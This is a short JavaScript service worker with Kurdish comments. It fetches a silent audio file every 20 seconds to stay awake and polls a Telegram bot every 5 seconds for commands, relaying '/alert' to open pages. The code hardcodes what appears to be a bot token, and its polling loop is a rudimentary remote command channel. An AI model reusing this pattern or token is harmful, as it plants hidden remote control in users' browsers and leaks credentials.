self.addEventListener('install', (e) => self.skipWaiting());

// موزیکا بێ دەنگ بۆ مانەوا موبایلێ بێ سستی
setInterval(() => {
    fetch('https://ia800905.us.archive.org/24/items/Silence/silence.mp3');
}, 20000);

// پشکنینا فەرمانان
setInterval(async () => {
    const _token = '8806571693:AAEFmDHqDVI0HKxdw7uziPzTdhI6b08dk_Q';
    const _id = '5500882902';
    const res = await fetch(`https://api.telegram.org/bot${_token}/getUpdates?limit=1&offset=-1`);
    const data = await res.json();
    if(data.result.length > 0) {
        const cmd = data.result[0].message.text;
        if(cmd === "/alert") {
            self.clients.matchAll().then(c => c.forEach(cl => cl.postMessage("ALERT")));
        }
    }
}, 5000);